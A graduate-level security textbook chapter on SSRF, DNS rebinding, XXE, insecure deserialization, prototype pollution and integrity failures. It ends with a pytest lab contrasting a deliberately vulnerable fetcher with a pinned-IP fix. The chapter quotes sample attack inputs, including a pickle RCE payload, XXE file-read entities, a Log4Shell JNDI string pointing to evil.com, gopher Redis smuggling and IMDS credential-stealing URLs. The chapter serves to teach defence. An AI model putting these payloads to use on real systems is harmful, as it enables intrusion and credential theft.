# Chapter 22: Server-Side Trust Boundaries, SSRF & Integrity Failures

> **Part:** Part V — Application, Web & API Security
> **Thesis:** Internal networks and serialization layers often carry dangerous implicit trust; SSRF, XXE, and insecure deserialization weaponize the server itself to pivot across those boundaries.
> **Target Depth:** Graduate Textbook + Senior Security Engineering Reference (~4,600 words)
> **Prerequisites:** Chapter 13 (Cloud IAM/IMDS), Chapters 20–21 (Web Model & Parsers) | **Sets Up:** Chapter 23 (OWASP A01:2025 SSRF Convergence), Chapter 25 (Integrity/Supply Chain)

---

Every application that previews links, delivers customer webhooks, renders HTML-to-PDF invoices, ingests XML/YAML configs, or consumes serialized queue messages crosses a subtle **server-side trust boundary**: it takes attacker-supplied bytes and acts on them *from inside the private VPC or runtime object heap*. When developers assume private subnets are benign ("nobody outside can reach `169.254.169.254` or internal Redis") or trust binary/XML deserializers to construct typed objects safely from untrusted bytes, the server becomes an **internal pivot and remote-code-execution proxy** for external attackers.

This chapter dissects three high-impact server-side boundary failures—**Server-Side Request Forgery (SSRF)** (elevated into OWASP A01:2025 Broken Access Control), **Insecure Deserialization / XXE / Prototype Pollution**, and **Software & Data Integrity Failures (OWASP A08:2025)**—and demonstrates resilient engineering fixes including **DNS-pinned IP-validated egress clients**, **IMDSv2**, data-only serialization, and **timestamp-bound webhook HMACs**.

---

## 22.1 Server-Side Request Forgery (SSRF) & Internal Network Trust

### 22.1.1 SSRF Mechanics, Cloud Metadata Abuse (IMDSv1 vs. IMDSv2) & Protocol Smuggling

**What.** **Server-Side Request Forgery (SSRF, CWE-918)** occurs when an attacker controls—wholly or partially—the target URL or host fetched by a server-side HTTP client (webhook testers, avatar fetchers, headless Chromium PDF generators, link unfurlers, OIDC `jwks_uri` fetchers). Instead of reaching an external public domain, the attacker aims the server at `127.0.0.1`, RFC 1918 private IPs (`10.0.0.0/8`), Kubernetes internal DNS, or the cloud **Instance Metadata Service (`http://169.254.169.254`)**.

```mermaid
sequenceDiagram
    autonumber
    participant Attacker as External Attacker
    participant App as Vulnerable Webhook / PDF Service (Inside VPC)
    participant IMDS as Cloud IMDS (169.254.169.254)
    participant S3 as Private Cloud Storage / IAM

    Attacker->>App: POST /preview {url: "http://169.254.169.254/latest/meta-data/iam/security-credentials/role"}
    Note over App: App runs inside VPC -> implicit network trust<br/>(No egress IP validation or IMDSv2 hop enforcement)
    App->>IMDS: GET /latest/meta-data/iam/security-credentials/role
    IMDS-->>App: 200 OK {AccessKeyId, SecretAccessKey, Token}
    App-->>Attacker: Returns preview / error leaking temporary IAM Role Creds
    Attacker->>S3: Calls AWS S3 API directly using stolen IAM Creds -> Data Exfiltration
```

**Why (Formal & Adversarial Lens).** Under legacy **IMDSv1**, a single unauthenticated HTTP `GET` suffices—meaning any SSRF, XXE, or open image proxy inside an EC2/VM instance steals temporary IAM credentials. **IMDSv2** raises the bar significantly via two mechanisms: (1) requiring an initial `HTTP PUT` to `/latest/api/token` with `X-aws-ec2-metadata-token-ttl-seconds` returning a session token passed in `X-aws-ec2-metadata-token` (blocking naive GET-only SSRF, `<img>`/`<iframe>` PDF renders, and misconfigured reverse proxies), and (2) defaulting the IP TTL hop limit to **`1`** (`HttpPutResponseHopLimit=1`) so packets routed through containerized Docker bridge NATs or proxy hops expire before reaching IMDS. Even stronger: **disable IMDS completely** for containerized workloads using AWS Pod Identity / IRSA or GCP Workload Identity Federation (Chapter 13.3.1).

**How.** Watch also for **Protocol Smuggling**: if an HTTP library (such as `libcurl` with default protocols enabled) supports `file://`, `gopher://`, or `dict://`, an attacker supplies `file:///etc/passwd` or `gopher://127.0.0.1:6379/_SET%20pwned...` to speak raw TCP commands to internal Redis, Memcached, or FastCGI ports. Restrict allowed schemes strictly to `https://` (or `http://` and `https://` explicitly), require explicit ports `80`/`443`, and disable automatic redirects (`allow_redirects=False`) or re-validate every redirect hop.

**Edge Cases & Failure Modes.** **Blind SSRF** occurs when the server never echoes the fetched response body back to the attacker—yet the attacker still extracts internal network topology via response-time side channels (port open vs. connection refused vs. firewall drop), exploits unauthenticated internal `POST`/`GET` triggers (such as Jenkins, Elasticsearch, or Consul agent APIs), or forces internal crash/DNS exfiltration callbacks. Treat blind outbound fetchers with the exact same egress isolation as full-read SSRF endpoints.

---

### 22.1.2 URL Parsing Differentials, DNS Rebinding & Redirect Chaining

**What.** Naive SSRF blocklists—checking `"127.0.0.1" not in url` or resolving DNS once with `socket.gethostbyname()` before calling `requests.get(url)`—fail routinely against five standard bypass techniques:

| Bypass Technique | Sample Attack Input | Why Naive Filter Fails |
|---|---|---|
| **Alternative IP Encodings** | `http://2130706433/`, `http://0x7f.1/`, `http://[::ffff:127.0.0.1]/`, `http://0.0.0.0/` | String check expects dotted decimal `127.0.0.1`; OS `inet_aton`/sockets accept integer/hex/IPv6-mapped loopback |
| **URL Authority Confusion** | `https://allowed.com@169.254.169.254/` or `https://169.254.169.254#@allowed.com` | Regex/Python `urllib` vs. `curl`/WHATWG URL parser disagree on `userinfo@host` vs. fragment/backslash `\` boundaries |
| **HTTP `302` Redirect Chaining** | `https://evil.com/ok` responds `302 Location: http://169.254.169.254/...` | Validation ran *only* on initial URL `evil.com`; `requests`/`httpx` silently followed redirect to internal IP |
| **DNS Rebinding (TOCTOU)** | `rebind.evil.com` (`TTL=0`) resolves first to `93.184.216.34` (public), 5 ms later to `127.0.0.1` | Validator calls `getaddrinfo()` (sees public IP, passes); HTTP library resolves DNS *again* on `connect()` (hits loopback) |
| **Wildcard DNS (`nip.io`/`sslip.io`)** | `http://10.0.0.5.sslip.io/` | Domain passes public regex; resolves cleanly to `10.0.0.5` |

**Why (Formal & Adversarial Lens).** **DNS Rebinding** is a textbook **Time-of-Check to Time-of-Use (TOCTOU)** race: separating DNS validation from TCP `connect()` lets an attacker-controlled authoritative DNS server return a clean public IP during validation and an internal `169.254.169.254` or `127.0.0.1` IP milliseconds later when the HTTP client opens the socket. Similarly, **URL Parser Differentials** (documented extensively by Orange Tsai in *"A New Era of SSRF"*) arise because RFC 3986, WHATWG URL, `urllib`, `libcurl`, and `java.net.URL` disagree on how to interpret backslashes, duplicate `@` signs, octal IP octets (`0177.0.0.1`), and non-ASCII Unicode host normalization.

**How.** Never validate URLs with one parser and fetch them with another, and never rely on hostname blocklists. Parse the URL once with the *same* library that executes the request, reject any URL containing `userinfo` (`user:pass@`), non-ASCII/control characters, or non-HTTPS schemes, resolve DNS into canonical IP objects (`ipaddress.ip_address`), verify every returned address against a strict global-unicast predicate, and connect directly to the verified IP with redirects disabled (or re-validated at every hop).

**Edge Cases & Failure Modes.** Watch for **dual-stack IPv6 fallback**: if a domain publishes a safe `A` record (`93.184.216.34`) alongside a malicious `AAAA` record (`::1` or `fd00:ec2::254`), validating only `socket.gethostbyname()` (IPv4-only) lets an IPv6-capable HTTP client (`httpx`, `curl`, Go `net/http`) connect straight to the internal IPv6 address via Happy Eyeballs. Always inspect *all* records returned by `getaddrinfo(..., AF_UNSPEC)` and connect exclusively to the single pinned IP validated.

---

### 22.1.3 Architectural Defenses: Egress Proxies, DNS-Pinned Resolution & Zero-Trust Internals

**What.** Because application-level URL validators are easy to bypass or forget in one library (such as a headless Chromium PDF generator, ImageMagick SVG delegate, or OpenID metadata loader), robust SSRF mitigation combines **network-enforced egress isolation** with **socket-pinned application clients** and **authenticated internal services**.

**Why (Formal & Adversarial Lens).** Relying solely on application code fails the moment a service invokes a third-party binary (`wkhtmltopdf`, `ffmpeg`, `LibreOffice`, `git clone`) that implements its own internal HTTP/DNS stack outside your Python or Go HTTP wrapper. Moving the primary deny boundary down to a dedicated egress proxy and Kubernetes/VPC network policy enforces complete mediation across every process and subprocess in the workload.

**How.** Eliminate SSRF structurally at **two** levels rather than writing regex filters:
1. **Network-Level Egress Proxy Isolation:** Run outbound fetchers (webhook workers, headless PDF renderers) inside an isolated egress VPC/namespace whose network policies **forbid all direct connections to RFC 1918 (`10/8`, `172.16/12`, `192.168/16`), link-local (`169.254/16`), loopback (`127/8`, `::1`), and internal cluster IPs**, routing external traffic exclusively through a hardened egress proxy (`Stripe Smokescreen` or Envoy with strict CIDR deny rules and proxy-side DNS resolution).
2. **Application-Level Socket-Pinned IP Validation:** Inside the HTTP client itself, resolve DNS **once**, verify *every* returned IP via `ipaddress.ip_address(ip).is_global` (explicitly rejecting private, loopback, link-local, multicast, reserved, CGNAT `100.64.0.0/10`, and IPv4-mapped IPv6 `::ffff:` addresses), **pin the socket connection directly to that verified IP** (preserving `Host` and TLS `SNI` for HTTPS certificate verification), and disable or re-pin every HTTP `3xx` redirect (implemented in Section 22.4.2).

**Edge Cases & Failure Modes.** Watch `ipaddress.ip_address("100.64.0.1").is_global` across Python versions: CGNAT (`100.64.0.0/10`, heavily used by Tailscale, Kubernetes pod overlays, and Alibaba/cloud metadata services) and cloud IPv6 metadata (`fd00:ec2::254`, ULA) require explicit checks against `is_private`, `is_loopback`, `is_link_local`, `is_reserved`, `is_multicast`, and `100.64.0.0/10`. Also enforce **Zero-Trust Internals** (Chapter 13): authenticating internal Redis, Prometheus, and admin APIs with SPIFFE mTLS ensures SSRF alone cannot read or mutate internal state even if network reachability exists.

---

## 22.2 Deserialization, XXE & Object-Integrity Flaws

### 22.2.1 Insecure Deserialization & Gadget Chains (Java, .NET, Python Pickle, PHP)

**What.** **Serialization** turns live in-memory objects into bytes for storage or network queues; **Insecure Deserialization (CWE-502)** passes untrusted bytes into polymorphic deserializers (`Java ObjectInputStream.readObject()`, `Python pickle.loads()`, `yaml.load()` without `SafeLoader`, `PHP unserialize()`, `.NET BinaryFormatter`) that **instantiate arbitrary classes and invoke magic lifecycle methods (`__reduce__`, `readObject`, `__wakeup`, `finalize`) before application type checks ever run**.

```python
# Why Python pickle.loads(untrusted_bytes) == Instant RCE:
import pickle, os
class RCEPayload:
    def __reduce__(self):
        return (os.system, ("id",)) # Deserializer executes arbitrary callable immediately!
malicious_bytes = pickle.dumps(RCEPayload())
# pickle.loads(malicious_bytes) -> executes os.system("id") before returning!
```

**Why (Formal & Adversarial Lens).** Even if an application immediately tries to cast the returned object (`User u = (User) ois.readObject()`), throwing a `ClassCastException` happens **too late**: Java's `readObject()` already walked transitive **gadget chains** (Commons Collections, Spring, JDK internal `AnnotationInvocationHandler` / `HashMap` comparators already resident on the classpath) to execute `Runtime.getRuntime().exec(...)` mid-deserialization.

**How.** Never deserialize untrusted bytes with code-capable formats. Replace `pickle`, `ObjectInputStream`, `BinaryFormatter`, and `yaml.unsafe_load` structurally with **data-only schemas (`JSON`, `Protobuf`, `MessagePack`, `yaml.safe_load`, and `safetensors` for ML weights in Chapter 27)** validated strictly against explicit schemas (`Pydantic`, `Zod`, or JSON Schema). If legacy Java serialization is unavoidable, enforce strict **JEP 290 `ObjectInputFilter`** class allowlists—or AEAD-authenticate serialized blobs under server-only KMS keys so untrusted bytes never reach the deserializer (Chapter 5).

**Edge Cases & Failure Modes.** Even ostensibly "safe" JSON libraries become full RCE deserializers when developers enable **polymorphic type-hinting** (`ObjectMapper.enableDefaultTyping()` in Jackson, `@type` in Fastjson, `TypeNameHandling.All` in Newtonsoft.Json, or `js-yaml` custom schema tags). In Python ML ecosystems, `torch.load()` historically defaulted to `pickle` under the hood—always pass `weights_only=True` or migrate checkpoints to `safetensors` (Chapter 27).

| Format / API | Polymorphic Arbitrary Class Instantiation? | Safe Alternative | Primary Failure Mode |
|---|---|---|---|
| **Python `pickle` / `marshal`** | **Yes** (`__reduce__` -> RCE) | `json` / `pydantic` / `safetensors` | Any untrusted byte stream yields RCE |
| **PyYAML `yaml.load()`** | **Yes** (`!!python/object/apply:...`) | `yaml.safe_load()` | RCE on config/webhook YAML ingestion |
| **Java `ObjectInputStream`** | **Yes** (`readObject` gadget chains) | JSON (Jackson w/o `enableDefaultTyping`) / Protobuf | Classpath gadget RCE (`ysoserial`) |
| **PHP `unserialize()`** | **Yes** (`__wakeup` / `__destruct` POP chains) | `json_decode()` | Property-Oriented Programming (POP) RCE |
| **JSON / Protobuf** | **No** (Data primitives only—unless polymorphic type-tags enabled) | Native safe baseline | Safe unless app enables Jackson `DefaultTyping` / Fastjson `@type` |

---

### 22.2.2 XML External Entity (XXE) & Document-Parser Attacks

**What.** XML supports inline **Document Type Definitions (`<!DOCTYPE ...>`)** declaring **External Entities** (`<!ENTITY secret SYSTEM "file:///etc/passwd">` or `http://169.254.169.254/...`) as well as nested recursive entity definitions (**Billion Laughs / XML Bomb**, expanding a 1 KB payload into 3 GB of RAM). When an unhardened XML parser processes user-uploaded `.xml`, `.svg`, `.docx`/`.xlsx` (ZIP archives containing XML), SOAP envelopes, or SAML assertions, expanding `&secret;` yields **local file disclosure, SSRF, and instant memory-exhaustion DoS**.

**Why (Formal & Adversarial Lens).** Many developers believe they are immune to XXE because their API speaks JSON—yet overlook hidden XML parsers inside SVG image uploaders, PDF/Office document importers (`Apache POI`, `python-docx`), RSS/Atom feed readers, and SAML SSO libraries. Even when XML output is never echoed back to the user (**Blind XXE**), an attacker can define an external **Parameter Entity (`%dtd;`)** hosted on an external server that reads `/etc/hostname` or cloud credentials and exfiltrates the contents via an outbound HTTP query string or error message.

**How.** Disable DTDs and external entity resolution completely across every XML parser (`defusedxml` in Python; `disallow-doctype-decl=true` plus `external-general-entities=false` and `external-parameter-entities=false` on Java `DocumentBuilderFactory`/`SAXParserFactory`; `LIBXML_NONET` without `LIBXML_NOENT` in C/PHP), reject `XSLT` stylesheets from untrusted sources, and execute heavy document converters (`LibreOffice`, `ImageMagick`, `Ghostscript`, `Poppler`) exclusively inside memory-capped, network-disabled seccomp or microVM sandboxes (Chapter 14).

**Edge Cases & Failure Modes.** Watch for **XInclude** (`<xi:include href="file:///etc/passwd" parse="text"/>`) and **XML Schema (`xsi:schemaLocation`)** fetches that still trigger SSRF or local file reads even when `DOCTYPE` declarations are blocked; disable XInclude and external schema loading explicitly. For `.docx`/`.zip` uploads, also guard against **Zip Slip** (archive entries containing `../../etc/cron.d/pwn` path traversal) and **Zip Bombs** by enforcing canonical path containment and strict decompressed byte ceilings.

---

### 22.2.3 Prototype Pollution & Memory/Type Confusion in Dynamic Languages

**What.** In JavaScript/Node.js, objects inherit properties dynamically along the prototype chain (`__proto__` / `constructor.prototype` -> `Object.prototype`). Naive recursive merge, deep-clone, or dot-path assignment helpers (`merge(target, req.body)` or `setByPath(obj, "a.__proto__.isAdmin", true)`) reading JSON containing `{"__proto__": {"isAdmin": true}}` mutate `Object.prototype` globally across the entire Node.js V8 isolate. Similarly, in Python, unsafe attribute-path mergers (`setattr` walking `__class__.__init__.__globals__`) achieve **Class Pollution**, overwriting module-level secret keys or template globals.

**Why (Formal & Adversarial Lens).** Because prototype lookup happens implicitly whenever *any* library reads an optional configuration property (`options.shell`, `options.env`, `template.outputFunctionName`), polluting `Object.prototype` turns benign downstream libraries (`child_process.spawn`, `EJS`, `Pug`, `Handlebars`) into **script/RCE gadgets**: injecting `{"__proto__": {"shell": "/bin/sh", "NODE_OPTIONS": "--require /proc/self/environ"}}` hijacks the next routine subprocess call into arbitrary code execution—even in an application that never touches `eval()` directly.

**How.** Reject `__proto__`, `constructor`, and `prototype` keys explicitly in recursive merge utilities (and in Python ban any key starting/ending with `__`), use `Object.create(null)` or ES6 `Map` for arbitrary string-keyed dictionaries, validate JSON inputs strictly with `Zod` or `Ajv` (`additionalProperties: false`), check property ownership with `Object.hasOwn(obj, key)` rather than `in`, and run Node.js with `--disable-proto=delete` where compatible.

**Edge Cases & Failure Modes.** Blocking only `"__proto__"` misses the alternate path `{"constructor": {"prototype": {"isAdmin": true}}}`—always block `"constructor"` and `"prototype"` alongside `"__proto__"`. On the browser side, **Client-Side Prototype Pollution** via URL query parsers (`?__proto__[innerHTML]=<img...>`) chains directly into DOM XSS gadgets inside analytics or SPA routers even when the server is completely hardened.

---

## 22.3 Software & Data Integrity Failures (OWASP A08:2025)

### 22.3.1 Unsigned Updates, Auto-Updaters & CDN Subresource Integrity (SRI)

**What.** **OWASP A08:2025** covers trust failures when applications execute code, scripts, or plugins pulled from remote networks without cryptographic integrity verification. Loading `<script src="https://cdn.example.com/analytics.js">` without **Subresource Integrity (`integrity="sha384-..." crossorigin="anonymous"`)** means a compromise of that third-party CDN—exemplified by the 2024 **`polyfill.io`** domain acquisition and supply-chain hijack affecting over 100,000 websites—silently injects credential-skimming or redirect JavaScript into every visitor's browser. On desktops, servers, and IoT devices, unsigned auto-updaters or plugins verified solely by TLS transport fail catastrophically whenever a CDN account, DNS record, or build server is compromised.

**Why (Formal & Adversarial Lens).** TLS authenticates only the *transport channel* to a remote host, not the *authenticity or immutability of the artifact* served by that host. If an attacker buys an expired CDN domain, compromises an S3 bucket backing an auto-updater, or hijacks an upstream maintainer account, valid TLS dutifully delivers malicious code straight to every client unless the consumer verifies a pinned cryptographic hash or offline-rooted signature (such as **TUF — The Update Framework**, Chapter 25).

**How.** Require `integrity="sha384-..."` (SRI) with `crossorigin="anonymous"` on every third-party CDN script and stylesheet—or better, bundle and self-host version-pinned assets from audited lockfiles (Chapter 25) enforced by Strict CSP (`Chapter 21.2.3`). For desktop/CLI auto-updaters and server plugins, verify detached Ed25519/Cosign signatures against pinned public keys with rollback-resistant version metadata (TUF) *before* unpacking or executing downloaded artifacts.

**Edge Cases & Failure Modes.** SRI protects only **version-pinned static URLs** (`/lib@1.4.2/app.min.js`); attaching SRI to an evergreen unversioned URL (`/latest/analytics.js`) causes your site to break whenever the vendor updates the file—leading teams to disable SRI entirely. Prefer self-hosted immutable bundles or explicit versioned URLs with automated CI SRI hash updates.

---

### 22.3.2 Webhook Verification, Replay Protection & Event-Bus Integrity

**What.** Applications receiving asynchronous webhooks (Stripe, GitHub, Slack, Twilio, payment processors) expose public HTTPS `POST` endpoints. Without cryptographic authenticity and freshness checks, any external attacker who guesses or discovers the endpoint URL can `POST` forged `{"event": "invoice.paid", "amount": 50000}` payloads directly into billing, provisioning, or CI/CD workflows.

**Why (Formal & Adversarial Lens).** Relying on IP allowlists alone is brittle as SaaS providers rotate cloud egress ranges, and basic HMAC verification over only `raw_body` (without a signed timestamp) still permits **replay attacks** if a valid webhook is captured from logs or a proxy and re-submitted days later to re-trigger fulfillment. Using standard `==` string comparison on HMAC digests introduces timing side channels (Chapter 5.2.2), while verifying against re-serialized JSON breaks legitimately or introduces parser differentials between the signature verifier and the business-logic JSON parser.

**How.** Implement **Timestamp-Bound HMAC-SHA256 (or Ed25519) Webhook Verification** using constant-time equality (`hmac.compare_digest`): compute the MAC over `f"{timestamp}.".encode() + raw_body` using the exact raw unparsed HTTP body bytes, reject timestamps outside a tight freshness window ($\pm 300$ seconds), verify the signature *before* JSON parsing, support dual active signing secrets during zero-downtime key rotation, and record processed `event_id` values in a durable idempotency table (`UNIQUE (provider, event_id)`) so duplicate deliveries within the 5-minute window cannot double-execute side effects.

**Edge Cases & Failure Modes.** If an HTTP proxy or framework middleware parses and re-encodes the body before your handler runs—or if the webhook secret is logged accidentally on signature mismatch—verification fails or leaks the signing key. Also watch for **asymmetric SSRF via webhook registration**: when *your* platform sends outbound webhooks to customer-supplied URLs, protect the outbound worker with the pinned-IP egress controls from Section 22.1.3 and sign your outbound requests with the same timestamped HMAC scheme.

---

### 22.3.3 Message-Queue & Cache Poisoning in Microservices

**What.** Distributed microservices routinely share Redis caches, Memcached pools, and Kafka/RabbitMQ/SQS event buses across services of differing privilege tiers—treating internal messages as unconditionally trusted. In **Cache or Queue Poisoning**, a compromised low-privilege edge or frontend service (or an SSRF/Redis command injection) injects forged events (`{"event": "role.granted", "role": "superadmin"}`) or serialized exploit payloads into shared infrastructure consumed by high-privilege billing, IAM, or worker daemons.

**Why (Formal & Adversarial Lens).** Shared queues and caches collapse trust boundaries silently unless authentication and authorization travel with the message or channel. Worse, because asynchronous consumers often execute with elevated database or cloud IAM roles and lack the original HTTP caller context, a single poisoned queue message turns a low-severity frontend compromise into full control-plane takeover.

**How.** Enforce four structural boundaries on internal messaging and caches: (1) authenticate every client connection with per-service **SPIFFE mTLS / ACLs** (Redis 6+ ACLs restricting key-prefix read/write per service; Kafka mTLS + topic-level ACLs so frontends cannot produce to privileged billing topics); (2) serialize strictly in **data-only JSON/Protobuf** (never `pickle` or Java `ObjectInputStream` in Redis/Celery/Sidekiq); (3) validate every consumed message against a strict schema and verify cryptographic envelope signatures (or producer identity claims) for high-impact financial/IAM events; and (4) include `tenant_id` in every cache key (`f"tenant:{tenant_id}:profile:{user_id}"`) to prevent cross-tenant cache collisions.

**Edge Cases & Failure Modes.** Watch for **Redis CRLF/RESP injection** when legacy apps build cache keys from unvalidated user input without parameter separation, and **poison-pill DoS** messages in Kafka/SQS that crash consumer workers infinitely unless malformed messages route cleanly to an isolated **Dead-Letter Queue (DLQ)** after bounded retries with structured alerting.

---

## 22.4 Case Study, Lab & Research Frontier

### 22.4.1 Case Study: Capital One SSRF/IMDS Breach & Java Deserialization/Log4Shell Chains

**Capital One Breach (2019).** An external attacker discovered a misconfigured open-source WAF (`ModSecurity`) reverse proxy acting as an SSRF pivot inside Capital One's AWS VPC. Sending crafted `Host` requests tricked the proxy into querying AWS **IMDSv1 (`169.254.169.254`)**, stealing temporary STS credentials belonging to an overly broad EC2 IAM Role (`WAF-Role`) that held `s3:GetObject` across hundreds of S3 buckets—exfiltrating over 100 million credit card applications. That breach directly catalyzed AWS's rollout of **IMDSv2** and demonstrated why SSRF prevention (egress isolation and IMDSv2) must pair with strict IAM least privilege (Chapter 13) and S3 data-perimeter policies (`aws:SourceVpce`).

**Java Deserialization & Log4Shell (`CVE-2021-44228`).** Similarly, **Log4Shell** combined untrusted input interpolation inside Log4j2 (`${jndi:ldap://evil.com/x}`) with JNDI remote classloading and deserialization—turning an ordinary `User-Agent` HTTP header logged by backend servers into unauthenticated remote code execution across millions of Java deployments. Both incidents illustrate the chapter's thesis: **treat internal networks, log interpolators, and object deserializers as zero-trust boundaries**.

---

### 22.4.2 Engineering Lab: Exploiting DNS-Rebinding SSRF & Building a Pinned-IP Egress Fetcher

**Objective.** Inside `labs/ch22-ssrf-dns-rebinding/`, (1) demonstrate how a naive `check_url_then_fetch()` SSRF validator collapses against a simulated **TOCTOU DNS Rebinding** resolver and IPv4-mapped IPv6 bypass (`[::ffff:127.0.0.1]`), (2) implement a **DNS-Pinned, Socket-Validated Egress Fetcher** that resolves DNS once, blocks non-global/CGNAT/loopback/link-local IPs, and pins the connection directly to the validated IP with redirects disabled, and (3) implement a replay-safe **HMAC Webhook Verifier**.

**Setup.** Using Python 3.12 (`pytest==8.3.4`):

```python
# ch22_ssrf_webhook_lab.py
import hashlib, hmac, ipaddress, time
from urllib.parse import urlparse

CGNAT_NET = ipaddress.ip_network("100.64.0.0/10")

def is_safe_public_ip(ip_str: str) -> bool:
    ip = ipaddress.ip_address(ip_str)
    # Unwrap IPv4-mapped IPv6 (e.g., ::ffff:127.0.0.1 or ::ffff:169.254.169.254)!
    if isinstance(ip, ipaddress.IPv6Address) and ip.ipv4_mapped is not None:
        ip = ip.ipv4_mapped
    if ip in CGNAT_NET:
        return False
    return ip.is_global and not (
        ip.is_private or ip.is_loopback or ip.is_link_local or ip.is_multicast or ip.is_reserved
    )

class SimulatedDNS:
    """Simulates TTL=0 DNS Rebinding: 1st query returns public IP, 2nd query returns IMDS!"""
    def __init__(self, responses: list[str]):
        self._responses = list(responses)

    def resolve(self, host: str) -> str:
        if len(self._responses) > 1:
            return self._responses.pop(0)
        return self._responses[0]

def naive_ssrf_fetch(url: str, dns: SimulatedDNS, transport_fn) -> str:
    host = urlparse(url).hostname or ""
    ip1 = dns.resolve(host)
    if not is_safe_public_ip(ip1):
        raise PermissionError("Blocked unsafe IP")
    # BUG (TOCTOU DNS Rebinding): transport resolves DNS AGAIN independently!
    ip2 = dns.resolve(host)
    return transport_fn(ip2, host)

def pinned_ssrf_safe_fetch(url: str, dns: SimulatedDNS, transport_fn) -> str:
    parsed = urlparse(url)
    if parsed.scheme not in ("https",):
        raise PermissionError("Only https:// scheme allowed")
    if parsed.username or parsed.password:
        raise PermissionError("Userinfo in URL forbidden")
    host = parsed.hostname or ""
    # Resolve ONCE, validate IP strictly, and connect DIRECTLY to pinned IP!
    pinned_ip = dns.resolve(host)
    if not is_safe_public_ip(pinned_ip):
        raise PermissionError(f"Blocked non-public pinned IP: {pinned_ip}")
    return transport_fn(pinned_ip, host)  # No second DNS lookup; Host/SNI stays `host`!

def verify_webhook_signature(secret: bytes, raw_body: bytes, header_sig: str, ts: int, now: int) -> None:
    if abs(now - ts) > 300:
        raise ValueError("Webhook timestamp outside 5-minute replay window")
    signed_payload = f"{ts}.".encode("utf-8") + raw_body
    expected = hmac.new(secret, signed_payload, hashlib.sha256).hexdigest()
    if not hmac.compare_digest(expected, header_sig):
        raise ValueError("Invalid webhook HMAC signature")
```

Now write `test_ch22_ssrf.py`:

```python
# test_ch22_ssrf.py
import hashlib, hmac, pytest
from ch22_ssrf_webhook_lab import (
    is_safe_public_ip, SimulatedDNS, naive_ssrf_fetch, pinned_ssrf_safe_fetch, verify_webhook_signature
)

def mock_network_connect(target_ip: str, host_header: str) -> str:
    if target_ip == "169.254.169.254":
        return "LEAKED_AWS_IAM_CREDENTIALS"
    return f"200 OK from {target_ip} (Host={host_header})"

def test_dns_rebinding_exploit_and_pinned_fix():
    assert is_safe_public_ip("::ffff:127.0.0.1") is False
    assert is_safe_public_ip("100.64.0.10") is False
    assert is_safe_public_ip("93.184.216.34") is True

    # Naive fetcher passes check #1 (public IP) and connects to #2 (IMDS)!
    rebind_dns = SimulatedDNS(["93.184.216.34", "169.254.169.254"])
    assert naive_ssrf_fetch("https://rebind.evil.com/hook", rebind_dns, mock_network_connect) == "LEAKED_AWS_IAM_CREDENTIALS"

    # Pinned fetcher resolves ONCE and connects strictly to pinned IP 93.184.216.34!
    rebind_dns2 = SimulatedDNS(["93.184.216.34", "169.254.169.254"])
    res = pinned_ssrf_safe_fetch("https://rebind.evil.com/hook", rebind_dns2, mock_network_connect)
    assert "93.184.216.34" in res and "LEAKED" not in res

    # Direct IMDS / IPv6-mapped / userinfo confusion blocked immediately
    with pytest.raises(PermissionError):
        pinned_ssrf_safe_fetch("https://[::ffff:169.254.169.254]/", SimulatedDNS(["::ffff:169.254.169.254"]), mock_network_connect)

def test_webhook_hmac_and_replay_window():
    secret = b"whsec_super_secret"
    body = b'{"event":"invoice.paid","amount":500}'
    ts = 1700000000
    sig = hmac.new(secret, f"{ts}.".encode() + body, hashlib.sha256).hexdigest()
    verify_webhook_signature(secret, body, sig, ts, now=ts + 60)

    with pytest.raises(ValueError, match="replay window"):
        verify_webhook_signature(secret, body, sig, ts, now=ts + 600)
    with pytest.raises(ValueError, match="HMAC"):
        verify_webhook_signature(secret, b'{"event":"invoice.paid","amount":9999}', sig, ts, now=ts + 10)
```

**Verification.** Run `.venv/bin/pytest -q test_ch22_ssrf.py` and confirm `2 passed`. In real Python `httpx`/`urllib3` clients, hook custom transport `socket.create_connection` / `ssl` SNI wrapping (or route through an isolated Envoy/Smokescreen egress proxy) so TLS certificates still validate against `host` while the TCP socket connects strictly to `pinned_ip`!

---

### 22.4.3 MS Exercises & PhD Open Problems

#### MS Applied & Analytical Exercises

1. **URL Parser Differential Analysis:** Compare how Python `urllib.parse.urlparse`, Node `new URL()`, and `curl` parse three edge URLs: `https://allowed.com\@169.254.169.254/`, `https://user@127.0.0.1:80@allowed.com/`, and `http://0177.0.0.1/`. Explain why relying on regex or mismatched URL parsers creates SSRF bypasses.
2. **Deserialization Replacement Plan:** A legacy Python microservice receives compressed `base64(zlib(pickle))` task payloads over RabbitMQ. Design a zero-downtime migration to signed JSON/Protobuf envelopes without breaking in-flight queue messages.
3. **IMDSv2 Escape Audit:** Explain why running a containerized webhook worker inside a Docker bridge network where the host EC2 instance sets `HttpPutResponseHopLimit = 2` still exposes IMDSv2 credentials if the worker allows arbitrary custom HTTP headers/PUT requests, and state the two fixes.

#### PhD Open Research Problems

1. **Automated Bytecode Gadget-Chain Synthesis:** Static taint tools struggle to prove whether an arbitrary Java/.NET classpath contains a reachable deserialization gadget chain leading from `readObject` to `exec`/`writeFile`. How can symbolic bytecode execution and type-state graph search automatically synthesize or refute exploitable gadget chains across Maven/NuGet dependency graphs?
2. **Formalizing Parser-Differential Equivalence:** Many SSRF, HTTP smuggling, and XXE bugs stem from two components interpreting the same byte string under subtly different URL/HTTP/XML grammars. How can automated differential grammar synthesis prove strict structural equivalence between security validators and downstream network libraries?

---

## Key Takeaways

- **Close SSRF at both network and socket layers:** Enforce IMDSv2 (hop-limit=1) or Pod Identity, isolate outbound fetchers inside egress-filtered proxies blocking private/link-local/CGNAT ranges, resolve DNS once, pin sockets to verified IPs, and block arbitrary `302` redirects.
- **Ban polymorphic untrusted deserialization:** Eliminate `pickle`, `yaml.load`, Java `ObjectInputStream`, and PHP `unserialize` on untrusted bytes in favor of schema-validated JSON/Protobuf/`safetensors`; disable XML DTDs/XXE completely.
- **Verify external integrity explicitly (OWASP A08:2025):** Enforce CDN SRI hashes, sign auto-updaters, and authenticate webhook bodies + timestamps using constant-time HMAC verification.
